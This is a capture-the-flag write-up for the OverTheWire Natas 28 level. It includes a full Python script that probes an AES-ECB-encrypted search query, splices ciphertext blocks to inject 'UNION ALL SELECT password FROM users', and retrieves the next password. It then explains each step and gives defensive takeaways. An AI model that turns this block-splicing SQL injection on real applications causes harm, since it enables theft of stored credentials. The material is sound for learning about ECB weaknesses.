# Natas 28 → Level 29

## Level Task
Find the Natas 29 password. The UI is a jokes database where submitting text returns matching jokes — but no source code is provided for this level (black box).

## My Understanding
The actual response doesn't come from `index.php` directly, but from a separate `search.php` page that takes an encoded `query` parameter. This strongly suggests the query is being encrypted/encoded, likely passed to a backend database query. Through testing (single characters, then increasing input lengths), we can determine the structure of the encoding — specifically, that it's AES in ECB mode, which encrypts data in independent fixed-size (16-byte) blocks. Because ECB mode doesn't chain blocks together, identical plaintext blocks always produce identical ciphertext blocks, which allows "cutting and pasting" encrypted blocks from different captured responses to construct a new valid ciphertext containing injected SQL — without ever needing to know the encryption key.

## Solution
```python
import requests
import base64
from urllib.parse import unquote
import string

charset = string.ascii_lowercase

user = 'natas28'
password = '[CURRENT-LEVEL_PASSWORD]'
url = f'http://natas28.natas.labs.overthewire.org'

# Start session
session = requests.Session()
print('Session Started')

# Print query string for a charset or lowercase ascii characters
print('Printing query string for lowercase ascii characters')
for char in charset:
    data = {'query': char}
    response = session.post(url, auth=(user, password), data=data, allow_redirects=False)
    query_str = unquote(response.headers.get('Location')).split('query=')[1]
    print(f'{char} : {query_str}')

# Test query of 1 to 100 a's
print("Testing inputs of 1 a to 100 a's")
for i in range(0, 100):
    data = {'query': i * 'a'}
    response = session.post(url, auth=(user, password), data=data, allow_redirects=False)
    query_str = unquote(response.headers.get('Location')).split('query=')[1]
    print(f'{i} : {query_str}')

# Generate header and footer of the forged payload
print('Generating Header and Footer for the exploit payload')
data = {'query': ' ' * 10}
response = session.post(url, auth=(user, password), data=data, allow_redirects=False)
query_str = unquote(response.headers.get('Location')).split('query=')[1]
base_payload = base64.b64decode(query_str.encode('utf-8'))
header = base_payload[:48]
footer = base_payload[48:]

# Generate exploit payload with injection
print('Generating the exploit payload with injection')
injection = ' ' * 9 + "' UNION ALL SELECT password FROM users;#"
data = {'query': injection}
response = session.post(url, auth=(user, password), data=data, allow_redirects=False)
query_str = unquote(response.headers.get('Location')).split('query=')[1]
exploit_payload = base64.b64decode(query_str.encode('utf-8'))

# Calculate Size of exploit payload
print('Calculating the size of the exploit payload')
size = len(injection) - 10
while size % 16 != 0:
    size += 1
num_blocks = int(size / 16)

# Encode the payload and send it to the search.php page as a query
print("Encoding and sending and request to the search.php page")
all_payload = header + exploit_payload[48:(48 + 16 * num_blocks)] + footer
encoded_payload = base64.b64encode(all_payload)
response = session.get(url=url + '/search.php', auth=(user, password), params={'query': encoded_payload}, allow_redirects=False)
print(response.text)
```

## Command Breakdown
- `charset`, `user`, `password`, `url` — basic setup: candidate characters, current-level credentials, target base URL.
- `session = requests.Session()` — opens a persistent HTTP session for all requests.
- `for char in charset: ... session.post(...)` — submits each lowercase letter individually to observe how the server transforms input into a `Location: search.php?query=<ciphertext>` redirect, revealing basic encoding behavior.
- `for i in range(0, 100): ...` — incrementally increases input length by one `'a'` per request to detect where the resulting ciphertext length jumps by exactly 16 bytes — the signature of a block cipher's block boundary.
- `data = {'query': ' ' * 10}` — sends exactly 10 spaces; combined with the server's fixed query prefix, this is chosen to align the input precisely at a 16-byte AES block boundary (filling blocks 0–47, so the 11th byte starts a fresh 48th-byte-aligned block).
- `base_payload = base64.b64decode(...)` — decodes the returned ciphertext into raw bytes.
- `header = base_payload[:48]` / `footer = base_payload[48:]` — splits the ciphertext into the encrypted prefix (first 48 bytes/3 blocks) and the encrypted suffix (padding/closing SQL), to be reused later as "glue" around our injected blocks.
- `injection = ' ' * 9 + "' UNION ALL SELECT password FROM users;#"` — 9 spaces (instead of 10) account for the server escaping our single quote (`'` → `\'`, 2 bytes), so the total still lands exactly on the 48-byte block boundary, meaning the actual SQL injection text starts cleanly at the start of a new block.
- `exploit_payload = base64.b64decode(...)` — decodes the ciphertext produced from the injection request, which now contains our SQL payload encrypted into clean, block-aligned chunks.
- `size = len(injection) - 10` / `while size % 16 != 0: size += 1` / `num_blocks = int(size/16)` — calculates how many full 16-byte encrypted blocks are needed to contain the injected SQL text, rounding up to the nearest block.
- `all_payload = header + exploit_payload[48:(48+16*num_blocks)] + footer` — "splices" together the original header blocks, the newly encrypted injection blocks, and the original footer blocks into one new ciphertext — classic ECB block-shuffling.
- `encoded_payload = base64.b64encode(all_payload)` — re-encodes the spliced raw ciphertext back into base64 so `search.php` will accept it as a valid `query` parameter.
- `response = session.get(url=url+'/search.php', ..., params={'query': encoded_payload}, allow_redirects=False)` — sends the forged ciphertext directly to the actual query-processing endpoint.
- `print(response.text)` — when the server decrypts and executes the spliced query, each block decrypts independently (since ECB doesn't chain blocks), producing a valid SQL statement with our injected `UNION` clause, and the response reveals the `natas29` password.

## Key Takeaways
- AES in ECB mode is insecure for anything beyond trivial use cases because identical plaintext blocks always produce identical ciphertext blocks, enabling block-level cut-and-paste attacks without ever knowing the key.
- Careful, methodical probing (character-by-character, then length-by-length) can reveal a cryptosystem's internal block structure even in a fully black-box scenario.
- Always use an authenticated encryption mode with chaining (e.g., AES-GCM, AES-CBC with proper HMAC) instead of ECB for anything carrying sensitive or attacker-influenced data.